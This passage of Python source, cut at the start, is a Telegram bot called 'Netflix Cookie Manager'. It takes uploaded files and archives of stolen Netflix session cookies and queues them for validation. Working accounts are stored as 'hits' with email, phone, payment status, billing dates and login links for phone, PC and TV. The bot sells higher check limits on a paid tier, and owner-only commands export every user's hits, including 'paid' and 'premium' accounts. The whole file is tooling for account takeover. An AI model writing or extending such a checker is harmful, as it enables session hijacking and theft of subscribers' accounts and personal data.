                              reply_markup=simple_back_markup(), parse_mode="Markdown")

    elif call.data == "show_plans":
        text = (
            "💎 **Plans & Pricing**\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "🆓 **Free**\n• 5 checks/day\n• 5 cookies/check\n\n"
            "⭐️ **Pro**\n• Unlimited checks\n• Unlimited cookies\n• Priority queue\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"📩 **Buy:** {OWNER_USERNAME}"
        )
        bot.edit_message_text(text, call.message.chat.id, call.message.message_id,
                              reply_markup=plans_markup(), parse_mode="Markdown")

    elif call.data == "open_collector":
        markup = telebot.types.InlineKeyboardMarkup()
        markup.add(telebot.types.InlineKeyboardButton("🍪 Open Cookie Collector", web_app=telebot.types.WebAppInfo(url=WEBAPP_URL)))
        markup.add(telebot.types.InlineKeyboardButton("🔙 Back", callback_data="back_to_main"))
        bot.edit_message_text("🍪 Use the web app to merge cookies:", call.message.chat.id,
                              call.message.message_id, reply_markup=markup)

    elif call.data == "back_to_main":
        user_state.pop(user_id, None)
        user = get_user(user_id)
        plan_emoji = "👑" if user_id == OWNER_ID else ("⭐️" if user["plan"] == "pro" else "🆓")
        plan_display = "PRO (permanent)" if user_id == OWNER_ID else user["plan"].upper()
        bot.edit_message_text(
            f"**🎬 Netflix Cookie Manager**\n\n{plan_emoji} Plan: **{plan_display}**\n\nChoose an option below.\n\n👤 Owner: {OWNER_USERNAME}",
            call.message.chat.id, call.message.message_id,
            reply_markup=main_menu_markup(), parse_mode="Markdown"
        )

# ========================== FILE HANDLING ==========================
@bot.message_handler(content_types=['document'])
def handle_document(message):
    user_id = message.chat.id
    fname = (message.document.file_name or "").lower()

    if user_state.get(user_id) != "awaiting_netflix_file":
        if fname.endswith('.txt') or fname.endswith('.zip') or fname.endswith('.rar'):
            user_state[user_id] = "awaiting_netflix_file"
        else:
            bot.reply_to(message, "⚠️ Send a .txt, .zip or .rar cookie file.")
            return

    with rate_lock:
        now = time.time()
        last = user_last_check.get(user_id, 0)
        if now - last < 3:
            wait = int(3 - (now - last))
            bot.reply_to(message, f"⏳ Wait {wait}s before sending again.")
            return
        user_last_check[user_id] = now

    allowed, msg = can_check(user_id)
    if not allowed:
        bot.reply_to(message, msg, parse_mode="Markdown")
        return

    with active_lock:
        if user_id in active_users:
            bot.reply_to(message, "⏳ Your previous check is still running.")
            return
        active_users[user_id] = True

    try:
        file_info = bot.get_file(message.document.file_id)
        data = bot.download_file(file_info.file_path)
        filename = message.document.file_name.lower()
        is_zip = filename.endswith('.zip')
        is_rar = filename.endswith('.rar')

        if is_zip or is_rar:
            user = get_user(user_id)
            arc_type = "RAR" if is_rar else "ZIP"
            reading_msg = bot.reply_to(message,
                f"📥 **Reading {arc_type} archive...**\n"
                f"[░░░░░░░░░░] 0%\n"
                f"⏳ Extracting cookies, please wait...",
                parse_mode="Markdown"
            )
            tmp_path = f"/tmp/cookies_{user_id}_{int(time.time())}.{'zip' if is_zip else 'rar'}"
            with open(tmp_path, 'wb') as f:
                f.write(data)

            def update_reading(pct, status="Extracting..."):
                try:
                    bar_filled = int(pct / 10)
                    bar = "█" * bar_filled + "░" * (10 - bar_filled)
                    bot.edit_message_text(
                        f"📥 **Reading {arc_type} archive...**\n"
                        f"[{bar}] {pct}%\n"
                        f"⏳ {status}",
                        message.chat.id, reading_msg.message_id,
                        parse_mode="Markdown"
                    )
                except:
                    pass

            update_reading(30, "Opening archive...")
            try:
                if is_zip:
                    arc = zipfile.ZipFile(tmp_path)
                    names = arc.namelist()
                    def read_arc(name): return arc.read(name)
                else:
                    import subprocess, shutil
                    # Try unar first, fallback to unrar/rarfile
                    UNAR_BIN = "/nix/store/2d21pgcfwaqs56j0hg26gngjmfvqg4cj-unar-1.10.8/bin/unar"
                    out_dir = f"/tmp/rar_out_{user_id}_{int(time.time())}"
                    os.makedirs(out_dir, exist_ok=True)
                    cookies = []
                    try:
                        update_reading(40, "Extracting archive...")
                        # Try unar if available
                        if os.path.exists(UNAR_BIN):
                            proc = subprocess.run(
                                [UNAR_BIN, "-o", out_dir, "-f", tmp_path],
                                capture_output=True, timeout=60,
                                stdin=subprocess.DEVNULL
                            )
                        else:
                            # Fallback: use rarfile Python library
                            update_reading(45, "Using rarfile library...")
                            rf = rarfile.RarFile(tmp_path)
                            rf.extractall(out_dir)
                            rf.close()

                        update_reading(70, "Scanning files...")
                        txt_files_paths = []
                        for root, dirs, files in os.walk(out_dir):
                            for fn in files:
                                if fn.lower().endswith('.txt'):
                                    txt_files_paths.append(os.path.join(root, fn))

                        if user["plan"] != "pro" and user_id != OWNER_ID:
                            if len(txt_files_paths) > FREE_MAX_FILES_PER_ZIP:
                                with active_lock:
                                    if user_id in active_users: del active_users[user_id]
                                try:
                                    bot.edit_message_text(
                                        f"❌ Free plan: max {FREE_MAX_FILES_PER_ZIP} .txt files.\n💎 Upgrade: {OWNER_USERNAME}",
                                        message.chat.id, reading_msg.message_id
                                    )
                                except:
                                    pass
                                shutil.rmtree(out_dir, ignore_errors=True)
                                try: os.remove(tmp_path)
                                except: pass
                                return

                        update_reading(85, f"Parsing {len(txt_files_paths)} files...")
                        def _read_txt(fp):
                            try:
                                with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
                                    return extract_cookies_from_text(f.read())
                            except:
                                return []
                        with ThreadPoolExecutor(max_workers=32) as ex:
                            for r in ex.map(_read_txt, txt_files_paths):
                                cookies.extend(r)

                    except Exception as rar_err:
                        print(f"RAR extraction error: {rar_err}")
                    finally:
                        shutil.rmtree(out_dir, ignore_errors=True)

                    if not cookies:
                        with active_lock:
                            if user_id in active_users: del active_users[user_id]
                        try: os.remove(tmp_path)
                        except: pass
                        try:
                            bot.edit_message_text(
                                "❌ No valid Netflix cookies found in this RAR file.\n\n"
                                "💡 Make sure the .rar contains .txt cookie files.",
                                message.chat.id, reading_msg.message_id
                            )
                        except:
                            bot.reply_to(message, "❌ No valid Netflix cookies found in this RAR file.")
                        return
                    try: os.remove(tmp_path)
                    except: pass
                    user_state.pop(user_id, None)
                    try:
                        bot.edit_message_text(
                            f"📦 RAR extracted ✅\n"
                            f"🍪 Found **{len(cookies)}** cookies\n"
                            f"⚡ Starting check...",
                            message.chat.id, reading_msg.message_id,
                            parse_mode="Markdown"
                        )
                    except:
                        pass
                    status_msg = reading_msg
                    task_queue.put((user_id, message.chat.id, cookies, status_msg.message_id))
                    return

                # ZIP handling continues here
                txt_files = [n for n in names if n.lower().endswith('.txt')]
                if user["plan"] != "pro" and user_id != OWNER_ID:
                    if len(txt_files) > FREE_MAX_FILES_PER_ZIP:
                        with active_lock:
                            del active_users[user_id]
                        bot.reply_to(message, f"❌ Free plan: max {FREE_MAX_FILES_PER_ZIP} .txt files per archive.\n💎 Upgrade: {OWNER_USERNAME}")
                        arc.close()
                        os.remove(tmp_path)
                        return

                update_reading(60, f"Parsing {len(txt_files)} files...")
                cookies = []
                def _read_zip_txt(name):
                    try:
                        content = read_arc(name).decode('utf-8', errors='ignore')
                        return extract_cookies_from_text(content)
                    except:
                        return []
                with ThreadPoolExecutor(max_workers=16) as ex:
                    for r in ex.map(_read_zip_txt, txt_files):
                        cookies.extend(r)
                arc.close()

            finally:
                try: os.remove(tmp_path)
                except: pass
        else:
            content = data.decode('utf-8', errors='ignore')
            cookies = extract_cookies_from_text(content)

        if not cookies:
            with active_lock:
                del active_users[user_id]
            bot.reply_to(message, "❌ No valid Netflix cookies found in this file.")
            return

        max_cookies = get_max_cookies(user_id)
        if len(cookies) > max_cookies:
            with active_lock:
                del active_users[user_id]
            bot.reply_to(message, f"❌ **Limit!**\nMax {max_cookies} cookies/check.\nYou sent {len(cookies)}.\n💎 Upgrade: {OWNER_USERNAME}", parse_mode="Markdown")
            return

        user_state.pop(user_id, None)
        status_msg = bot.reply_to(message, f"🔄 Checking {len(cookies)} cookies...\n✅ Hits: 0")
        task_queue.put((user_id, message.chat.id, cookies, status_msg.message_id))

    except Exception as e:
        bot.reply_to(message, f"❌ Error: {e}")
        with active_lock:
            if user_id in active_users:
                del active_users[user_id]

# ========================== COMMANDS ==========================
def _build_hits_file(hits, label="HITS"):
    """Write hits rows to a .txt file and return filename. hits = list of DB rows."""
    filename = f"hits_{label.lower()}_{int(time.time())}.txt"
    with open(filename, 'w', encoding='utf-8') as f:
        f.write(f"👑 OWNER: {OWNER_USERNAME}\n")
        f.write("=" * 60 + "\n")
        f.write(f"📊 TOTAL {label}: {len(hits)}\n")
        f.write("=" * 60 + "\n\n")
        for i, h in enumerate(hits, 1):
            pay = h[7] if len(h) > 7 else "NO"
            pay_str = "✅ YES" if pay == "YES" else "❌ NO"
            f.write(f"🔥 HIT #{i}\n")
            f.write("━" * 40 + "\n")
            f.write(f"📧 Email      : {h[0]}\n")
            f.write(f"📞 Phone      : {h[6] if len(h) > 6 else 'N/A'}\n")
            f.write(f"📺 Plan       : {h[2]}\n")
            f.write(f"💳 Payment    : {pay_str}\n")
            f.write(f"👥 Profiles   : {h[8] if len(h) > 8 else 'N/A'}\n")
            f.write(f"🌍 Country    : {h[1]}\n")
            f.write(f"📅 Next Bill  : {h[9] if len(h) > 9 else 'N/A'}\n")
            f.write(f"📆 Since      : {h[10] if len(h) > 10 else 'N/A'}\n")
            f.write("──────────────────────────────────────\n")
            f.write(f"📱 Phone Link : {h[3]}\n")
            f.write(f"💻 PC Link    : {h[4]}\n")
            f.write(f"📺 TV Link    : {h[5]}\n")
            f.write("━" * 40 + "\n\n")
    return filename

def _get_hits_filtered(user_id, filter_type="all"):
    """Return hits filtered by type for a given user."""
    with db_lock:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            if filter_type == "paid":
                c.execute(
                    "SELECT email, country, plan, phone, pc, tv, phone_number, payment, profiles, next_bill, member_since "
                    "FROM hits WHERE user_id = ? AND payment = 'YES' ORDER BY timestamp DESC", (user_id,)
                )
            elif filter_type in ("premium", "standard", "basic"):
                # Case-insensitive LIKE match on plan name
                c.execute(
                    "SELECT email, country, plan, phone, pc, tv, phone_number, payment, profiles, next_bill, member_since "
                    "FROM hits WHERE user_id = ? AND LOWER(plan) LIKE ? ORDER BY timestamp DESC",
                    (user_id, f"%{filter_type}%")
                )
            else:
                c.execute(
                    "SELECT email, country, plan, phone, pc, tv, phone_number, payment, profiles, next_bill, member_since "
                    "FROM hits WHERE user_id = ? ORDER BY timestamp DESC", (user_id,)
                )
            return c.fetchall()

@bot.message_handler(commands=['hits'])
def export_hits(message):
    user_id = message.chat.id
    hits = get_all_hits(user_id)
    if not hits:
        bot.reply_to(message, "❌ No hits yet! Send a cookie file first.")
        return
    # Count by category
    paid   = sum(1 for h in hits if len(h) > 7 and h[7] == "YES")
    prem   = sum(1 for h in hits if h[2] and "premium" in str(h[2]).lower())
    std    = sum(1 for h in hits if h[2] and "standard" in str(h[2]).lower())
    bas    = sum(1 for h in hits if h[2] and "basic" in str(h[2]).lower())
    markup = telebot.types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        telebot.types.InlineKeyboardButton(f"📦 All ({len(hits)})",       callback_data=f"dlhits_all"),
        telebot.types.InlineKeyboardButton(f"💳 Paid ({paid})",           callback_data=f"dlhits_paid"),
    )
    markup.add(
        telebot.types.InlineKeyboardButton(f"👑 Premium ({prem})",        callback_data=f"dlhits_premium"),
        telebot.types.InlineKeyboardButton(f"📺 Standard ({std})",        callback_data=f"dlhits_standard"),
    )
    markup.add(
        telebot.types.InlineKeyboardButton(f"🎬 Basic ({bas})",           callback_data=f"dlhits_basic"),
    )
    bot.reply_to(message,
        f"🔥 **Your Hits — {len(hits)} total**\n\nChoose which to download:",
        reply_markup=markup, parse_mode="Markdown"
    )

@bot.callback_query_handler(func=lambda call: call.data.startswith("dlhits_"))
def dlhits_callback(call):
    bot.answer_callback_query(call.id)
    user_id = call.from_user.id
    filter_type = call.data.replace("dlhits_", "")
    label_map = {
        "all": "ALL", "paid": "PAID",
        "premium": "PREMIUM", "standard": "STANDARD", "basic": "BASIC"
    }
    label = label_map.get(filter_type, "HITS")
    hits = _get_hits_filtered(user_id, filter_type)
    if not hits:
        bot.send_message(user_id, f"❌ No {label} hits found.")
        return
    try:
        filename = _build_hits_file(hits, label)
        with open(filename, 'rb') as f:
            bot.send_document(user_id, f, caption=f"✅ {len(hits)} {label} hits exported!")
        os.remove(filename)
    except Exception as e:
        bot.send_message(user_id, f"❌ Error: {e}")

@bot.message_handler(commands=['users'])
def users_cmd(message):
    if message.chat.id != OWNER_ID:
        return
    with db_lock:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute("SELECT COUNT(*) FROM users")
            total = c.fetchone()[0]
            c.execute("SELECT COUNT(*) FROM users WHERE plan = 'pro' AND pro_expiry > ?", (int(time.time()),))
            pro = c.fetchone()[0]
            c.execute("SELECT COUNT(*) FROM users WHERE plan = 'free'")
            free = c.fetchone()[0]
            c.execute("SELECT COUNT(*) FROM hits")
            total_hits = c.fetchone()[0]
    bot.reply_to(message,
        f"📊 **Bot Statistics**\n"
        f"━━━━━━━━━━━━━━━━━━━\n"
        f"👥 Total users   : {total}\n"
        f"⭐️ Pro users     : {pro}\n"
        f"🆓 Free users    : {free}\n"
        f"━━━━━━━━━━━━━━━━━━━\n"
        f"🔥 Total hits DB : {total_hits}",
        parse_mode="Markdown"
    )

@bot.message_handler(commands=['checkuser'])
def checkuser_cmd(message):
    if message.chat.id != OWNER_ID:
        return
    args = message.text.split()
    if len(args) != 2:
        bot.reply_to(message, "Usage: /checkuser <user_id>")
        return
    try:
        uid = int(args[1])
        user = get_user(uid)
        hits = get_all_hits(uid)
        today = datetime.now().strftime("%Y-%m-%d")
        used = user["free_checks_used"] if user["last_check_date"] == today else 0
        if user["plan"] == "pro" and user["pro_expiry"] < int(time.time()):
            plan_display = "🆓 Free (expired)"
        elif user["plan"] == "pro":
            expiry = datetime.fromtimestamp(user["pro_expiry"]).strftime('%Y-%m-%d %H:%M')
            plan_display = f"⭐️ Pro (expires {expiry})"
        else:
            plan_display = "🆓 Free"
        max_checks = FREE_MAX_CHECKS_PER_DAY + user["bonus_checks"]
        max_cookies = FREE_MAX_COOKIES_PER_CHECK + user["bonus_cookies"]
        banned_str = "🚫 YES" if user["banned"] else "✅ No"
        bot.reply_to(message,
            f"👤 **User: {uid}**\n"
            f"━━━━━━━━━━━━━━━━━━━\n"
            f"📋 Plan       : {plan_display}\n"
            f"🚫 Banned     : {banned_str}\n"
            f"🔄 Checks     : {used}/{max_checks}/day\n"
            f"🍪 Max cookies: {max_cookies}/check\n"
            f"🔥 Total hits : {len(hits)}\n"
            f"👥 Referrals  : {user['referrals']}\n"
            f"➕ Bonus checks: {user['bonus_checks']}\n"
            f"➕ Bonus cookies: {user['bonus_cookies']}",
            parse_mode="Markdown"
        )
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {e}")

@bot.message_handler(commands=['ban'])
def ban_cmd(message):
    if message.chat.id != OWNER_ID:
        return
    args = message.text.split()
    if len(args) != 2:
        bot.reply_to(message, "Usage: /ban <user_id>")
        return
    try:
        uid = int(args[1])
        update_user(uid, banned=1)
        try:
            bot.send_message(uid, "🚫 You have been banned from this bot.")
        except:
            pass
        bot.reply_to(message, f"✅ User {uid} banned.")
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {e}")

@bot.message_handler(commands=['unban'])
def unban_cmd(message):
    if message.chat.id != OWNER_ID:
        return
    args = message.text.split()
    if len(args) != 2:
        bot.reply_to(message, "Usage: /unban <user_id>")
        return
    try:
        uid = int(args[1])
        update_user(uid, banned=0)
        try:
            bot.send_message(uid, "✅ You have been unbanned. You can use the bot again.")
        except:
            pass
        bot.reply_to(message, f"✅ User {uid} unbanned.")
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {e}")

@bot.message_handler(commands=['resetlimit'])
def resetlimit_cmd(message):
    if message.chat.id != OWNER_ID:
        return
    args = message.text.split()
    if len(args) != 2:
        bot.reply_to(message, "Usage: /resetlimit <user_id>")
        return
    try:
        uid = int(args[1])
        today = datetime.now().strftime("%Y-%m-%d")
        update_user(uid, free_checks_used=0, last_check_date=today, cooldown_until=0)
        try:
            bot.send_message(uid, "✅ Your daily check limit has been reset!")
        except:
            pass
        bot.reply_to(message, f"✅ Limit reset for user {uid}.")
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {e}")

@bot.message_handler(commands=['addbonus'])
def addbonus_cmd(message):
    if message.chat.id != OWNER_ID:
        return
    args = message.text.split()
    if len(args) != 4:
        bot.reply_to(message, "Usage: /addbonus <user_id> <extra_checks> <extra_cookies>\nExample: /addbonus 123456 10 20")
        return
    try:
        uid = int(args[1])
        extra_checks = int(args[2])
        extra_cookies = int(args[3])
        user = get_user(uid)
        new_checks = user["bonus_checks"] + extra_checks
        new_cookies = user["bonus_cookies"] + extra_cookies
        update_user(uid, bonus_checks=new_checks, bonus_cookies=new_cookies)
        max_checks = FREE_MAX_CHECKS_PER_DAY + new_checks
        max_cookies = FREE_MAX_COOKIES_PER_CHECK + new_cookies
        try:
            bot.send_message(uid, f"🎁 Your limits have been upgraded!\n• Checks/day: {max_checks}\n• Cookies/check: {max_cookies}")
        except:
            pass
        bot.reply_to(message, f"✅ Bonus added to {uid}:\n• Checks/day: {max_checks}\n• Cookies/check: {max_cookies}")
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {e}")

@bot.message_handler(commands=['prolist'])
def prolist_cmd(message):
    if message.chat.id != OWNER_ID:
        return
    with db_lock:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute("SELECT user_id, pro_expiry FROM users WHERE plan = 'pro' AND pro_expiry > ? ORDER BY pro_expiry ASC", (int(time.time()),))
            rows = c.fetchall()
    if not rows:
        bot.reply_to(message, "No active Pro users.")
        return
    lines = ["⭐️ **Active Pro Users:**\n"]
    for uid, expiry in rows:
        if uid == OWNER_ID:
            continue
        exp_str = datetime.fromtimestamp(expiry).strftime('%Y-%m-%d %H:%M')
        lines.append(f"• `{uid}` → expires {exp_str}")
    bot.reply_to(message, "\n".join(lines), parse_mode="Markdown")

@bot.message_handler(commands=['broadcast'])
def broadcast_cmd(message):
    if message.chat.id != OWNER_ID:
        return
    text = message.text.partition(' ')[2].strip()
    if not text:
        bot.reply_to(message, "Usage: /broadcast <message>")
        return
    with db_lock:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute("SELECT user_id FROM users WHERE banned = 0")
            uids = [r[0] for r in c.fetchall()]
    sent, failed = 0, 0
    for uid in uids:
        try:
            bot.send_message(uid, f"📢 **Message from owner:**\n\n{text}", parse_mode="Markdown")
            sent += 1
            time.sleep(0.05)
        except:
            failed += 1
    bot.reply_to(message, f"✅ Broadcast done!\nSent: {sent} | Failed: {failed}")

def _fmt_row(i, h, show_user=None):
    """Format a DB hit tuple (or dict) skipping N/A fields."""
    na = ("N/A", "", None)
    # h tuple: user_id(0), email(1), country(2), plan(3), phone(4), pc(5), tv(6),
    #          phone_number(7), payment(8), profiles(9), next_bill(10), member_since(11)
    if isinstance(h, dict):
        uid = h.get('user_id', '')
        email_v = h.get('email', 'N/A'); country_v = h.get('country', 'N/A')
        plan_v = h.get('plan', 'N/A'); lph = h.get('link_phone', '')
        lpc = h.get('link_pc', ''); ltv = h.get('link_tv', '')
        phone_v = h.get('phone_number', 'N/A'); pay = h.get('payment', 'NO')
        profiles_v = h.get('profiles', 'N/A'); nb_v = h.get('next_bill', 'N/A')
        ms_v = h.get('member_since', 'N/A')
    else:
        uid = h[0] if len(h) > 0 else ''
        email_v = h[1] if len(h) > 1 else 'N/A'; country_v = h[2] if len(h) > 2 else 'N/A'
        plan_v = h[3] if len(h) > 3 else 'N/A'; lph = h[4] if len(h) > 4 else ''
        lpc = h[5] if len(h) > 5 else ''; ltv = h[6] if len(h) > 6 else ''
        phone_v = h[7] if len(h) > 7 else 'N/A'; pay = h[8] if len(h) > 8 else 'NO'
        profiles_v = h[9] if len(h) > 9 else 'N/A'; nb_v = h[10] if len(h) > 10 else 'N/A'
        ms_v = h[11] if len(h) > 11 else 'N/A'
    out = [f"🔥 HIT #{i}\n", "━" * 40 + "\n"]
    if show_user:
        out.append(f"👤 User       : {show_user}\n")
    if email_v    not in na: out.append(f"📧 Email      : {email_v}\n")
    if phone_v    not in na: out.append(f"📞 Phone      : {phone_v}\n")
    if plan_v     not in na: out.append(f"📺 Plan       : {plan_v}\n")
    out.append(f"💳 Payment    : {'✅ YES' if pay == 'YES' else '❌ NO'}\n")
    if profiles_v not in na: out.append(f"👥 Profiles   : {profiles_v}\n")
    if country_v  not in na: out.append(f"🌍 Country    : {country_v}\n")
    if nb_v       not in na: out.append(f"📅 Next Bill  : {nb_v}\n")
    if ms_v       not in na: out.append(f"📆 Since      : {ms_v}\n")
    out.append("──────────────────────────────────────\n")
    out.append(f"📱 Phone Link : {lph}\n")
    out.append(f"💻 PC Link    : {lpc}\n")
    out.append(f"📺 TV Link    : {ltv}\n")
    out.append("━" * 40 + "\n\n")
    return out

@bot.message_handler(commands=['topusers'])
def topusers_cmd(message):
    if message.chat.id != OWNER_ID:
        return
    with db_lock:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute("SELECT user_id, COUNT(*) as cnt FROM hits GROUP BY user_id ORDER BY cnt DESC LIMIT 10")
            rows = c.fetchall()
    if not rows:
        bot.reply_to(message, "No hits in database yet.")
        return
    lines = ["🏆 **Top 10 Users by Hits:**\n"]
    for i, (uid, cnt) in enumerate(rows, 1):
        medal = {1: "🥇", 2: "🥈", 3: "🥉"}.get(i, f"{i}.")
        lines.append(f"{medal} `{uid}` — {cnt} hits")
    bot.reply_to(message, "\n".join(lines), parse_mode="Markdown")

@bot.message_handler(commands=['allhits'])
def allhits_cmd(message):
    if message.chat.id != OWNER_ID:
        return
    with db_lock:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute(
                "SELECT user_id, email, country, plan, phone, pc, tv, phone_number, payment, profiles, next_bill, member_since "
                "FROM hits ORDER BY timestamp DESC"
            )
            rows = c.fetchall()
    if not rows:
        bot.reply_to(message, "No hits in database.")
        return
    filename = f"all_hits_{int(time.time())}.txt"
    with open(filename, 'w', encoding='utf-8') as f:
        f.write(f"👑 OWNER: {OWNER_USERNAME}\n")
        f.write("=" * 60 + "\n")
        f.write(f"📊 TOTAL ALL HITS: {len(rows)}\n")
        f.write("=" * 60 + "\n\n")
        for i, h in enumerate(rows, 1):
            f.write("".join(_fmt_row(i, h, show_user=str(h[0]))))
    try:
        with open(filename, 'rb') as f:
            bot.send_document(message.chat.id, f, caption=f"✅ All hits: {len(rows)} accounts from all users.")
        os.remove(filename)
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {e}")

@bot.message_handler(commands=['paidhits'])
def paidhits_cmd(message):
    if message.chat.id != OWNER_ID:
        return
    with db_lock:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute(
                "SELECT user_id, email, country, plan, phone, pc, tv, phone_number, payment, profiles, next_bill, member_since "
                "FROM hits WHERE payment = 'YES' ORDER BY timestamp DESC"
            )
            rows = c.fetchall()
    if not rows:
        bot.reply_to(message, "❌ No paid hits in database.")
        return
    # Split by plan category
    categories = {
        "premium":  [h for h in rows if "premium"  in str(h[3]).lower()],
        "standard": [h for h in rows if "standard" in str(h[3]).lower()],
        "basic":    [h for h in rows if "basic"    in str(h[3]).lower()],
        "other":    [h for h in rows if not any(x in str(h[3]).lower() for x in ("premium","standard","basic"))],
    }
    # Show markup with counts
    markup = telebot.types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        telebot.types.InlineKeyboardButton(f"📦 All Paid ({len(rows)})",                    callback_data="ownerpaid_all"),
        telebot.types.InlineKeyboardButton(f"👑 Premium ({len(categories['premium'])})",    callback_data="ownerpaid_premium"),
    )
    markup.add(
        telebot.types.InlineKeyboardButton(f"📺 Standard ({len(categories['standard'])})", callback_data="ownerpaid_standard"),
        telebot.types.InlineKeyboardButton(f"🎬 Basic ({len(categories['basic'])})",        callback_data="ownerpaid_basic"),
    )
    bot.reply_to(message,
        f"💳 **Paid Hits — {len(rows)} total**\n\nChoose which plan to export:",
        reply_markup=markup, parse_mode="Markdown"
    )

@bot.callback_query_handler(func=lambda call: call.data.startswith("ownerpaid_"))
def ownerpaid_callback(call):
    if call.from_user.id != OWNER_ID:
        bot.answer_callback_query(call.id, "❌ Owner only.")
        return
    bot.answer_callback_query(call.id)
    filter_type = call.data.replace("ownerpaid_", "")
    with db_lock:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            if filter_type == "all":
                c.execute(
                    "SELECT user_id, email, country, plan, phone, pc, tv, phone_number, payment, profiles, next_bill, member_since "
                    "FROM hits WHERE payment = 'YES' ORDER BY timestamp DESC"
                )
            else:
                c.execute(
                    "SELECT user_id, email, country, plan, phone, pc, tv, phone_number, payment, profiles, next_bill, member_since "
                    "FROM hits WHERE payment = 'YES' AND LOWER(plan) LIKE ? ORDER BY timestamp DESC",
                    (f"%{filter_type}%",)
                )
            rows = c.fetchall()
    if not rows:
        bot.send_message(OWNER_ID, f"❌ No {filter_type.upper()} paid hits found.")
        return
    label = filter_type.upper()
    filename = f"paidhits_{label.lower()}_{int(time.time())}.txt"
    try:
        with open(filename, 'w', encoding='utf-8') as f:
            f.write(f"👑 OWNER: {OWNER_USERNAME}\n")
            f.write("=" * 60 + "\n")
            f.write(f"💳 PAID {label} HITS: {len(rows)}\n")
            f.write("=" * 60 + "\n\n")
            for i, h in enumerate(rows, 1):
                f.write("".join(_fmt_row(i, h, show_user=str(h[0]))))
        with open(filename, 'rb') as f:
            bot.send_document(OWNER_ID, f, caption=f"💳 {len(rows)} PAID {label} hits exported!")
        os.remove(filename)
    except Exception as e:
        bot.send_message(OWNER_ID, f"❌ Error: {e}")

@bot.message_handler(commands=['premiumaccounts'])
def premiumaccounts_cmd(message):
    if message.chat.id != OWNER_ID:
        return
    with db_lock:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute(
                "SELECT user_id, email, country, plan, phone, pc, tv, phone_number, payment, profiles, next_bill, member_since "
                "FROM hits WHERE LOWER(plan) LIKE '%premium%' ORDER BY timestamp DESC"
            )
            rows = c.fetchall()
    if not rows:
        bot.reply_to(message, "❌ No Premium accounts in database.")
        return
    filename = f"premium_accounts_{int(time.time())}.txt"
    try:
        with open(filename, 'w', encoding='utf-8') as f:
            f.write(f"👑 OWNER: {OWNER_USERNAME}\n")
            f.write("=" * 60 + "\n")
            f.write(f"👑 PREMIUM ACCOUNTS: {len(rows)}\n")
            f.write("=" * 60 + "\n\n")
            for i, h in enumerate(rows, 1):
                f.write("".join(_fmt_row(i, h)))
        with open(filename, 'rb') as f:
            bot.send_document(message.chat.id, f,
                caption=f"👑 {len(rows)} Premium Netflix accounts!")
        os.remove(filename)
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {e}")

@bot.message_handler(commands=['commands'])
def commands_cmd(message):
    if message.chat.id != OWNER_ID:
        return
    text = (
        "📋 **Owner Commands:**\n"
        "━━━━━━━━━━━━━━━━━━━\n"
        "👤 **User Management:**\n"
        "`/checkuser <id>` — See user info\n"
        "`/premium <id> <time>` — Give premium (30m / 1h / 2h)\n"
        "`/revoke <id>` — Remove premium\n"
        "`/ban <id>` — Ban user\n"
        "`/unban <id>` — Unban user\n"
        "`/resetlimit <id>` — Reset daily limit\n"
        "`/addbonus <id> <checks> <cookies>` — Add bonus\n"
        "\n📊 **Stats & Hits:**\n"
        "`/users` — Bot stats\n"
        "`/prolist` — Active Pro users\n"
        "`/topusers` — Top 10 by hits\n"
        "`/allhits` — Export ALL hits (all users)\n"
        "`/paidhits` — Export PAID hits with plan filter\n"
        "`/premiumaccounts` — Export Premium plan accounts\n"
        "\n📢 **Broadcast:**\n"
        "`/broadcast <msg>` — Message all users\n"
        "━━━━━━━━━━━━━━━━━━━"
    )
    bot.reply_to(message, text, parse_mode="Markdown")

@bot.message_handler(commands=['stats'])
def stats_cmd(message):
    user = get_user(message.chat.id)
    hits = get_all_hits(message.chat.id)
    bot.reply_to(message, f"Plan: {user['plan']}\nChecks used: {user['free_checks_used']}\nReferrals: {user['referrals']}\nHits stored: {len(hits)}")

@bot.message_handler(commands=['clear'])
def clear_cmd(message):
    user_id = message.chat.id
    with db_lock:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute("DELETE FROM hits WHERE user_id = ?", (user_id,))
            conn.commit()
    with active_lock:
        if user_id in active_users:
            del active_users[user_id]
    bot.reply_to(message, "✅ All hits cleared.")

# ========================== KEEP ALIVE SERVER ==========================
class KeepAliveHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"Bot is running 24/7!")
    def log_message(self, format, *args):
        pass

def run_keep_alive():
    port = int(os.environ.get("PORT", 3000))
    server = HTTPServer(("0.0.0.0", port), KeepAliveHandler)
    server.serve_forever()

Thread(target=run_keep_alive, daemon=True).start()

# ========================== START BOT ==========================
print("🚀 BOT STARTED — Polling mode")
_409_backoff = 30
while True:
    try:
        bot.infinity_polling(timeout=60, long_polling_timeout=30, skip_pending=True)
    except Exception as e:
        err_str = str(e)
        if "409" in err_str:
            print(f"⚠️ 409 conflict — waiting {_409_backoff}s...")
            try: bot.stop_polling()
            except: pass
            time.sleep(_409_backoff)
            _409_backoff = min(_409_backoff + 15, 90)
            try:
                requests.get(
                    f"https://api.telegram.org/bot{TOKEN}/deleteWebhook?drop_pending_updates=true",
                    timeout=10
                )
            except: pass
            time.sleep(3)
        else:
            _409_backoff = 30
            print(f"⚠️ Bot crashed: {e} — restarting in 5s...")
            try: bot.stop_polling()
